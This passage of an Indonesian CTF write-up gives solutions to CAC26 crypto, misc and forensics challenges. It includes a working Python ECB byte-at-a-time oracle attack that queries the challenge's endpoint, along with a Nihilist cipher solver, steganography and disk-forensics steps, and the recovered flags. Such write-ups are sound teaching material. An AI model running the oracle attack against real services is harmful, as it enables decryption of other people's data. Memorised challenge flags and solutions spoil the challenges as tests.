Pertama, minta ciphertext untuk pad saja. Blok pada indeks blok menjadi target. Lalu buat kamus: kirim pad + byte\_yang\_sudah\_diketahui + kandidat , dan bandingkan blok ciphertext yang sama. Jika bloknya sama, kandidat tersebut adalah byte rahasia berikutnya. Flag diawali dengan CAC26{ , sehingga byte-byte itu bisa langsung dipakai sebagai bagian awal yang sudah diketahui. Jalankan pencarian hanya pada alfabet yang masuk akal untuk flag, misalnya huruf, angka, \_ , - , dan kurung kurawal. Berhenti setelah karakter } ditemukan. karena ECB memetakan blok plaintext yang sama ke ciphertext yang sama, tebakan yang membuat satu blok persis sama dengan blok target akan menghasilkan ciphertext blok yang identik. Ini mengubah enkripsi yang seharusnya satu arah menjadi oracle tebakan untuk blok pesan tetap.

Skrip berikut melakukan serangan di atas terhadap endpoint yang diberikan pada soal. Jalankan hanya pada target CTF tersebut. Ia menampilkan byte yang ditemukan satu per satu dan berhenti saat memperoleh } .

**solve.py**

```text
import concurrent.futures
import string
import requests

URL = "https://segel.cac26.my.id/api/seal"
PREFIX_LEN = 6
KNOWN = "CAC26{"
ALPHABET = string.ascii_letters + string.digits + "_{}-"
```

```text
def oracle(data: str) -> bytes:
response = requests.get(URL, params={"data": data}, timeout=20)
response.raise_for_status()
return bytes.fromhex(response.json()["ciphertext"])
```

```text
def block(ciphertext: bytes, index: int) -> bytes:
start = 16 * index
return ciphertext[start:start + 16]
```

```text
# Panjang pesan tetap yang ditemukan dari peralihan panjang ciphertext.
# Ada 6 byte awalan; total plaintext awal 29 byte sebelum padding.
SECRET_LEN = 23

with concurrent.futures.ThreadPoolExecutor(max_workers=12) as pool:
for i in range(len(KNOWN), SECRET_LEN):
pad_len = 15 - ((PREFIX_LEN + i) % 16)
pad = "A" * pad_len
block_index = (PREFIX_LEN + pad_len + i) // 16

target = block(oracle(pad), block_index)

requests_by_future = {
pool.submit(oracle, pad + KNOWN + candidate): candidate
for candidate in ALPHABET
}

found = None

for future in concurrent.futures.as_completed(requests_by_future):
candidate = requests_by_future[future]
try:
if block(future.result(), block_index) == target:
found = candidate
```

```text
try:
if block(future.result(), block_index) == target:
found = candidate
break
except requests.RequestException:
continue

for future in requests_by_future:
future.cancel()

if found is None:
raise RuntimeError(f"Byte offset {i} tidak ditemukan")

KNOWN += found
print(f"offset {i}: {found!r} -> {KNOWN}")

if found == "}":
break

print("Flag:", KNOWN)
```

**python3 solve.py**

```text
offset 22: '}' -> CAC26{3cb_p4tt3rn_l34k}
Flag: CAC26{3cb_p4tt3rn_l34k}
```

Pengujian ini bukan bagian dari serangan kriptografi, tetapi berguna untuk mendokumentasikan validasi layanan.

**Plaintext**

```text
GET /api/seal
```

Hasil yang diamati adalah 200 OK dan ciphertext yang sama dengan input kosong. Parameter kosong juga diterima:

**Plaintext**

```text
GET /api/seal?data=
```

Untuk payload sangat panjang, pengujian data= diikuti 5.000 karakter A menghasilkan 400 Bad Request dengan pesan server:

**Plaintext**

```text
Request Line is too large (5028 > 4094)
```

Error ini terjadi karena batas panjang request line HTTP, bukan karena padding AES atau kelemahan kripto. Jangan gunakan payload sebesar itu saat mereproduksi serangan; payload yang diperlukan hanya pendek.

**FLAG**

```text
CAC26{3cb_p4tt3rn_l34k}
```

### Transkrip Nilai

Deskripsi

140 Pts

Arsip transkrip nilai dari semester lalu tersimpan dalam satu berkas. Ada angka-angka yang tidak seharusnya dibaca oleh siapa pun di luar ruang akademik.

![Screenshot 30](CyanAcademy2026/screenshot-30.png)

Diberikan file json dengan isi enkripsi rsa dengan n, e, dan c diketahui, untuk soal seperti ini, kita cukup gunakan tools rsa decrypt online:

![Screenshot 31](CyanAcademy2026/screenshot-31.png)

**FLAG**

```text
CAC26{rs4_t4np4_p4dd1ng}
```

## MISC

### Notulen Rapat

Deskripsi

210 Pts

Arsip notulen BEM menyimpan deretan angka dan satu kunci rapat. Angka-angka itu tidak dibaca seperti angka biasa.

File: notulen\_rapat.txt Flag format: CAC26{...} Author: MahMud

**cat notulen\_rapat.txt**

```text
Notulen rapat BEM - arsip internal.
Kunci: BEMKAMPUS
Ciphertext: 52 46 46 48 50 47 44 67 37 26 25 34 36 38
Format flag: CAC26{...}, isi tanpa spasi.
```

Ada kunci berupa kata BEMKAMPUS , 9 huruf dan ciphertext berupa angka 14 angka. Pola kunci kata + ciphertext angka itu ciri khas cipher berbasis angka. Deskripsi bilang angka tidak dibaca seperti angka biasa. Artinya angka itu bukan kode ASCII atau nilai desimal biasa, tapi harus ditafsirkan dengan aturan tertentu. Semua angka dua digit dengan digit pertama hanya 2 sampai 6. Kalau satu angka adalah hasil penjumlahan dua koordinat Polybius masing-masing 11 sampai 55, rentang ini cocok

angka dikurangi nilai huruf kunci (A=0 atau A=1), lalu diambil modulo 26, 36, 62, atau 95 dan diubah jadi karakter. Saya mencoba semua kombinasi lewat script

**Plaintext**

```text
mod 26, A=0, offset 65 : ZQIMYJDVTZVWAM
mod 26, A=1, offset 64 : BYGGYHHJDBDUUM
```

tidak ada hasil yang berbentuk kata. Angka dua digit dengan digit pertama 2 sampai 6 itu bukan nilai huruf tunggal, melainkan pasangan (baris, kolom).

Saya coba Nihilist, tapi kotak Polybius dibuat dari alfabet biasa (A B C D E / F G H I K / ...), bukan dari kunci. Hasil dekripsi penuh karakter tak valid (tanda ? berarti angka hasil pengurangan tidak ada di kotak)

**Plaintext**

```text
kotak standar + kunci standar : ?LDH?E?G?D??A?
kotak standar + kunci berkata : QONOPOHUDECFGH
```

hasilnya tidak terbaca. Baris pertama penuh ? artinya hasil pengurangan jatuh di luar kotak, jadi susunan kotaknya salah. Kuncinya bukan cuma untuk penjumlahan, tapi juga untuk menyusun kotak. Petunjuk pentingnya: kotak Polybius disusun dari kunci yang sama.

Tulis huruf kunci BEMKAMPUS tanpa huruf berulang: B E M K A P U S (huruf M kedua dibuang). Lanjutkan dengan sisa alfabet yang belum muncul, dan gabungkan I/J jadi satu (kotak 5x5 hanya muat 25 huruf) Isi kotak baris demi baris

Hasil kotaknya

**1**

**2**

**3**

**4**

**5**

**1**

```text
B    E    M    K    A
```

**2**

```text
P    U    S    C    D
```

**3**

```text
F    G    H    I    L
```

**4**

```text
N    O    Q    R    T
```

**5**

```text
V    W    X    Y    Z
```

Koordinat tiap huruf dibaca (baris/ kolom). Contoh:  B = 11, E = 12, M = 13, K = 14, A = 15, P = 21, U = 22, S = 23. Nihilist yang benar memakai kotak yang dikunci, sehingga orang yang tidak tahu kunci tidak bisa membuat kotak yang sama. Itulah kenapa percobaan dengan kotak standar menghasilkan ?.

Koordinat kunci yang berulang kunci 9 huruf, ciphertext 14 angka, jadi kunci diulang:

**Plaintext**

```text
B   E    M   K    A   M    P    U    S    B   E   M   K   A
11 12 13  14  15   13   21  22   23 11  12 13 14 15
```

Enkripsi Nihilist: ciphertext = koordinat(plaintext) + koordinat(kunci) . Jadi untuk dekripsi: koordinat(plaintext) = ciphertext - koordinat(kunci) , lalu cari angkanya di kotak. Contoh angka pertama: 52 - 11 = 41. Di kotak, baris 4 kolom 1 adalah N. Plaintext: NIHILISTKAMPUS

teksnya membentuk kata yang bermakna (nama cipher itu sendiri, "nihilist", ditambah "kampus" yang nyambung dengan tema BEM). Semua 14 angka berhasil diterjemahkan tanpa satu pun ? , padahal pada percobaan yang salah banyak angka gagal diterjemahkan. Itu bukti kuat bahwa kotak dan kuncinya benar.

**solve.py**

```text
import string
key = "BEMKAMPUS"
cipher = [52,46,46,48,50,47,44,67,37,26,25,34,36,38]

alpha = string.ascii_uppercase.replace("J", "")
order = ""
for ch in key + alpha:
if ch not in order:
order += ch
coord = {ch: (i // 5 + 1) * 10 + (i % 5 + 1) for i, ch in enumerate(order)}
rev = {v: k for k, v in coord.items()}
for r in range(5):
print(" ".join(order[r*5:(r+1)*5]))
plain = ""
for i, c in enumerate(cipher):
k = coord[key[i % len(key)]]
plain += rev[c - k]
print(f"{c} - {k} = {c-k} -> {rev[c-k]}")
print("plaintext:", plain)
print("flag: CAC26{" + plain.lower() + "}")
```

Koordinat kunci yang berulang kunci 9 huruf, ciphertext 14 angka, jadi kunci diulang:

**Plaintext**

```text
B   E    M   K    A   M    P    U    S    B   E   M   K   A
11 12 13  14  15   13   21  22   23 11  12 13 14 15
```

**python3 solve.py**

```text
plaintext: NIHILISTKAMPUS
flag: CAC26{nihilistkampus}
```

Saya sempat submit CAC26{NIHILISTKAMPUS} huruf kapital semua dan ditolak. Dekripsi Nihilist secara alami menghasilkan huruf kapital, tapi flag yang diterima memakai huruf kecil: CAC26{nihilistkampus}

**FLAG**

```text
CAC26{nihilistkampus}
```

### Best Move Only

Deskripsi

220 Pts

i sacrifice my queen nc chess.cac26.my.id 9501

![Screenshot 32](CyanAcademy2026/screenshot-32.png)

Ini sih cuma main catur sampe checkmate dalam 5 langkah buat dapatin flagnya, dan seperti deskripsi soalnya, langkah pertama tentu saja korbankan ratunya, lalu tinggal follow-up gunakan bishop dan rook untuk skak rajanya dan pressure sampai checkmate.

**FLAG**

```text
CAC26{53ba7d95b9f6e5480366b2d94eba3077}
```

### Katalog Perpustakaan

Deskripsi

140 Pts

Katalog perpustakaan menyimpan daftar buku dan sejumlah penanda. Penanda itu tidak menunjuk ke rak, tetapi ke huruf-huruf tertentu.

![Screenshot 33](CyanAcademy2026/screenshot-33.png)

Diberikan file katalog.txt, kalau kita lihat isinya, terdapat 10 kalimat dengan dibawahnya terdapat kode angka yang sepertinya dapat mengarahkan kita ke flagnya. 1-1-9 = k 1-1-8 = a 1-1-7 = t 1-1-10 = a 1-5-3 = l 2-1-6 = o 1-4-5 = g 1-5-1 = b 1-1-5 = u 1-2-1 = k 1-2-5 = u terbentuklah kalimat katalogbuku, tinggal kita bungkus dengan CAC26{...} dan flagnya adalah CAC26{katalogbuku}

**FLAG**

```text
CAC26{katalogbuku}
```

### Pesan Kampus

Deskripsi

150 Pts

Notulen rapat kampus terlihat biasa. Di antara huruf-hurufnya, ada pesan yang tidak pernah ditulis di atas kertas.

![Screenshot 34](CyanAcademy2026/screenshot-34.png)

Terlihat seperti tulisan biasa, tapi kalau kita xxd, terlihat kalau ada byte tersembunyi yaitu e2808b dan e2808c diantara huruf-hurufnya, atau bentuk unicodenya adalah u200b dan u200c, kita ubah itu semua ke 0 dan 1 untuk mencoba dapatkan flagnya:

![Screenshot 35](CyanAcademy2026/screenshot-35.png)

![Screenshot 36](CyanAcademy2026/screenshot-36.png)

**FLAG**

```text
CAC26{z3r0_w1dth_k4mpus}
```

## FORENSIC

### Poster Ormawa

Deskripsi

130 Pts

Poster kegiatan ormawa ditemukan di folder publik. Dari luar, poster itu terlihat seperti poster biasa. Namun, ada sesuatu yang menempel di baliknya.

![Screenshot 37](CyanAcademy2026/screenshot-37.png)

Kita mulai dengan binwalk file png yang diberikan terlebih dahulu, terlihat kalau terdapat file zip didalamnya yang mengandung file flag.txt, maka langsung saja kita extract filenya untuk mendapatkan flagnya.

![Screenshot 38](CyanAcademy2026/screenshot-38.png)

**FLAG**

```text
CAC26{png_4pp3nd3d_z1p}
```

### Wifi Kampus

Deskripsi

140 Pts

Capture dari jaringan WiFi kampus malam itu terlihat ramai. Sebagian besar hanya percakapan biasa, tetapi ada satu aliran yang tidak pernah selesai.

![Screenshot 39](CyanAcademy2026/screenshot-39.png)

Diberikan file pcap, kita bukan dengan wireshark dan terlihat hanya terdapat beberapa stream http dan dns didalamnya, kita langsung saja liat isi streamnya:

![Screenshot 40](CyanAcademy2026/screenshot-40.png)

Terlihat didalamnya terdapat beberapa pecahan base64, langsung saja kita kumpulkan dan dekripsi:

![Screenshot 41](CyanAcademy2026/screenshot-41.png)

**FLAG**

```text
CAC26{http_3xf1l_l0g}
```

### Laptop Laboran

Deskripsi

150 Pts

Laptop laboran berhasil diamankan. Pemiliknya sempat menghapus beberapa berkas sebelum pergi, tetapi ruang kosong di disk masih menyimpan cerita.

Diberikan file .img.gz, kita extract terlebih dahulu menggunakan gunzip, lalu kita analisa file imgnya menggunakan tools autopsy.

![Screenshot 42](CyanAcademy2026/screenshot-42.png)

Terlihat terdapat dua file zip pada bagian encrypted file, yang berarti disini zipnya terenkripsi, oleh karena itu kita perlu caritahu keynya dulu di file lain.

![Screenshot 43](CyanAcademy2026/screenshot-43.png)

![Screenshot 44](CyanAcademy2026/screenshot-44.png)

Terlihat terdapat dua file .session\_key dan .bash\_history di bagian file text, yang mana kalau kita cek, .bash\_history memberitahu kita kalau flag ada di file backup.zip, dan passwordnya ada di .session\_key.

![Screenshot 45](CyanAcademy2026/screenshot-45.png)

![Screenshot 46](CyanAcademy2026/screenshot-46.png)

**FLAG**

```text
CAC26{d3l3t3d_z1p_l4b}
```
